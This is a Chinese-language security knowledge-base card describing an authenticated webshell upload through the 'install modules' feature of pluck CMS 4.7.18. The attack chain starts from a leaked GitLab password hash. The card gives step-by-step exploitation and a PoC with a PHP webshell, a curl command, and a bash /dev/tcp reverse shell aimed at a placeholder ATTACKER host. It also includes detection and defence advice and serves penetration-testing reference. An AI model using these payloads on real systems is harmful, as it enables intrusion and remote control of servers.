---
id: web-generic-file-upload-pluck-installmodule-zip-webshell
title: pluck CMS 4.7.18 后台「安装模块」上传 ZIP：任意 PHP 被解压到 data/modules/<包名>/ 直接访问 getshell（入口为 GitLab 泄露 pass.php 哈希破解）
type: scenario
domain: web
path: web/generic/file-upload
technique: pluck-installmodule-zip-extract-php-webshell
tags:
- pluck
- cms
- php
- file-upload
- module
- zip
- rce
- webshell
- gitlab
- sha512
cve: []
severity: critical
confidence: high
affected_versions: pluck 4.7.18（原文标注）
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1025
  verified_at: '2026-12-10T05:05:06+08:00'
  notes: 已对照原文核对：img04 页脚 pluck 4.7.18，img10 GitLab GreenAdmin/GreenHorn 仓库 data/settings/pass.php 泄露 $ww = d5443aef… SHA-512，img11 CrackStation 反查 sha512 得 iloveyou1，img14 搜索命中 Exploit-DB Pluck v4.7.18 RCE，img15 zip notevil.zip x.php，img16 admin.php?action=installmodule 上传 notevil.zip，img17 /data/modules/notevil/x.php?cmd=id 回显 uid=33(www-data)。原理（install module ZIP 解压到 Web 可达 data/modules/<包名>/ 且 PHP 可直接执行）与证据一致；与 4.7.16 主题安装卡（CVE-2022-26965，info.php 执行）入口/版本/落盘方式不同，独立成卡成立。affected_versions 已在 meta 中为 pluck 4.7.18（原文标注）。未验证点：原文未给 CVE（Exploit-DB 为未编号 RCE），PoC 未在本机执行。
url: /docs/web/generic/file-upload/web-generic-file-upload-pluck-installmodule-zip-webshell/
draft: false
kb_aliases:
- pluck 4.7.18 RCE
- pluck install modules getshell
- data/modules webshell
- notevil.zip
- pluck 后台模块上传
- pass.php sha512 CrackStation
- GitLab /data 源码泄露
---

## 一句话结论

pluck CMS 4.7.18 后台的「安装模块（install modules）」功能接受任意 ZIP 包并解压到 Web 可访问的 `data/modules/<包名>/` 目录，包内 PHP 文件不解包过滤即可被直接请求执行；攻击者获得后台口令后（本案例：目标 GitLab 暴露的源码仓库 `data/settings/pass.php` 泄露管理员 SHA-512 哈希，CrackStation 解出明文），上传内含 `x.php`（`system($_GET[cmd])`）的 ZIP，访问 `/data/modules/notevil/x.php?cmd=id` 即获 www-data 命令执行。

## 原理

- **模块安装即任意解压**：pluck 的后台模块页面 `admin.php?action=installmodule` 允许上传模块 ZIP，服务端把包解压到 `data/modules/<zip 文件名>/`；模块系统信任包内容，不校验包内文件扩展名/路径，也不阻止 `.php`。
- **data 目录可被 Web 直接访问**：`data/modules/` 位于 Web 根之下，解压出的 PHP 文件 URL 直达（示例 `/data/modules/notevil/x.php`），由 PHP 解析执行——上传即 getshell，不需要主题 `info.php` 被包含执行那一类额外条件。
- **入口条件——后台口令**：本案例入口是目标 3000 端口暴露的 GitLab：`robots.txt` 明写 `Disallow: /data/`、`/docs/`，源码仓库（GreenAdmin/GreenHorn）中 `data/settings/pass.php` 保存管理员口令的 SHA-512 哈希（`$ww = 'd5443aef...'`）；CrackStation 预计算表直接反查出明文 `iloveyou1`，登录 `admin.php` 即取得后台。
- **为什么是完整 RCE**：解压出的 webshell 以 Web 服务账户（www-data）权限持续存在，可继续反弹 shell、升级交互、读取本地凭据（本案例后续从用户目录 PDF 的像素化截图恢复 root 口令提权）。
- **与主题安装链的区别**：主题安装依赖安装流程执行包内 `info.php`（CVE-2022-26965，pluck 4.7.16）；本链是模块安装把任意 PHP 直接解压进 `data/modules/` 静态可访问目录，源码路径与版本（4.7.18）不同。

## 触发条件

- 目标为 pluck CMS 4.7.18（或同功能实现、未修复的版本），后台登录页可达。
- 能获得管理员口令：弱口令/复用、源码泄露中的哈希被破解、配置文件泄露等（本案例为 GitLab 仓库泄露 SHA-512 后 CrackStation 破解）。
- 「安装模块」功能可用，`data/modules/` 可写且 Web 服务器解析其中的 `.php`。
- 上传通道未被 WAF 拦截 ZIP 内的 PHP 内容。

## 利用步骤

1. 信息收集：nmap 发现 80（pluck）与 3000（GitLab）等端口；访问 80 确认 pluck 版本（页脚 `pluck 4.7.18`）。
2. 检查 GitLab：`http://target:3000/` 存在公开仓库与 `/data`、`/docs` 目录；读 `robots.txt` 的 Disallow 项定位敏感目录；浏览 `data/settings/pass.php` 取得管理员口令哈希。
3. 破解哈希：将 SHA-512 哈希提交 CrackStation（或 hashcat 字典/规则），得到明文口令。
4. 登录 `http://target/admin.php`（输入口令），进入后台管理页。
5. 本地编写 webshell `x.php`（如 `<?php system($_GET['cmd']); ?>`），打包为 ZIP：`zip notevil.zip x.php`。
6. 后台 `modules → install modules`（`admin.php?action=installmodule`）上传 `notevil.zip`；包名成为目录名 `data/modules/notevil/`。
7. 访问 `http://target/data/modules/notevil/x.php?cmd=id` 验证命令执行（回显 `uid=33(www-data)`），随后上传反弹 shell 脚本（如 `rev.php`）建立交互会话。
8. 后渗透：读取用户目录文档/凭据，继续提权与横向（本案例后续从 PDF 中像素化密码截图恢复 root 口令）。

## PoC

```bash
# webshell 内容（x.php）
# <?php system($_GET['cmd']); ?>

# 打包并上传（后台 install modules 页面上传 notevil.zip）
zip notevil.zip x.php

# 访问解压出的 webshell
curl 'http://target/data/modules/notevil/x.php?cmd=id'
# uid=33(www-data) gid=33(www-data) groups=33(www-data)

# 反弹 shell（rev.php）
# <?php system("bash -c 'bash -i >& /dev/tcp/ATTACKER/443 0>&1'"); ?>
```

说明：ZIP 名决定解压目录名，可按需替换；PoC 未在本机执行。

## 变体与关联

- **上传点变体**：除模块安装外，主题安装（`admin.php?action=themeinstall`）也可投递 ZIP；不同版本执行/落盘位置不同，见 [[web-generic-file-upload-pluck-cve-2022-26965-theme-zip-info-php-rce]]（4.7.16 主题 `info.php` 执行写 shell）。
- **入口变体**：后台口令可通过弱口令、源码泄露哈希破解（本案例）、配置备份等取得；GitLab/源码仓库暴露时优先找 `data/settings/pass.php` 一类配置文件。
- **文件类型变体**：模块包内除 `.php` 外也可放 `.phtml` 等可解析后缀；若目标禁用某些后缀可在包内换名。
- **关联**：[[web-generic-file-upload-cms-addon-info-php-zip-installer-rce]]（CMS 插件/模块安装型 ZIP 解压 RCE 的通用模式）；[[web-generic-auth-nginx-ui-backup-unauth-key-leak]] 一类的「备份文件泄露凭据/密钥」思路。
- **边界**：需要后台权限；`data/modules` 被服务器 deny 或不解析 PHP 时需换主题/其他落地点。

## 检测与防御

- **检测**：后台 `install module` 操作日志与新增 `data/modules/<name>/` 目录；Web 日志中对 `/data/modules/*/*.php` 的访问与 `cmd=` 等参数；GitLab/仓库匿名可见性检查；大量后台口令失败后突然成功。
- **防御**：模块安装包做签名/白名单校验，解压时禁止可执行脚本与路径穿越；`data/` 目录禁止 PHP 解析（`php_admin_flag engine off` 或 Web 服务器规则）；限制 GitLab 仓库公开范围，移除 robots.txt 中的敏感路径暗示；后台启用强口令与 MFA，定期扫描泄露哈希；发现 webshell 后按应急流程清理并轮换全部相关凭据。
